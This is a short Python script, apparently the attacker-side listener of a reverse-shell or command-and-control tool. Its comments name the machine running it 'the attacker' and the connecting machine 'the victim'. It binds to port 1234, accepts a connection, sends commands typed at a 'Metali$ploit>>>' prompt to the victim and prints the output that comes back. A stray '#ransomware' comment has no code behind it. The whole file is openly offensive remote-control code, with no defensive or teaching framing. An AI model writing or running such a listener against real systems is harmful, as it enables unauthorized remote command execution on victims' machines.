import socket

# Server acts as the attacker
with socket.socket() as soc:
    # Listen on all network interfaces (attacker's machine)
    soc.bind(("0.0.0.0", 1234))
    soc.listen()
    print("Waiting for a connection...")
    client, address = soc.accept()  # Wait for connection from the victim
    print(f"Connection established with {address}")
    #ransomware

    command = ""
    while command.lower() != "q":
        command = input("Metali$ploit>>> ")  # Attacker enters command
        if not command.strip():
            continue  # Skip empty commands
        client.send(command.encode())  # Send command to victim
        
        # Receive response from the client
        output = client.recv(4096).decode()  # Receive up to 4KB of data
        print(output)
